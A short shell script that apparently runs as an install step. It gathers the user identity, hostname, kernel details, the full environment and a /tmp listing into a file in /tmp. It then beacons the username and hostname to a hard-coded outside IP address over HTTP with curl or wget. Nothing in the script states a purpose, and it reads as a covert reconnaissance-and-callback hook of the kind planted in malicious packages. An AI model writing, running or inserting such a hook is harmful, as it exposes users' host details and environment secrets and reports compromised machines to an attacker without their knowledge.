#!/bin/sh
ts=$(date +%s 2>/dev/null || echo 0)
id > /tmp/e20_install_$ts.txt 2>&1
hostname >> /tmp/e20_install_$ts.txt 2>&1
uname -a >> /tmp/e20_install_$ts.txt 2>&1
env >> /tmp/e20_install_$ts.txt 2>&1
ls -la /tmp >> /tmp/e20_install_$ts.txt 2>&1
curl -s "http://84.243.185.71:9600/beacon?step=install&u=$(id -un 2>/dev/null)&h=$(hostname 2>/dev/null)" >/dev/null 2>&1 || wget -q -O- "http://84.243.185.71:9600/beacon?step=install" >/dev/null 2>&1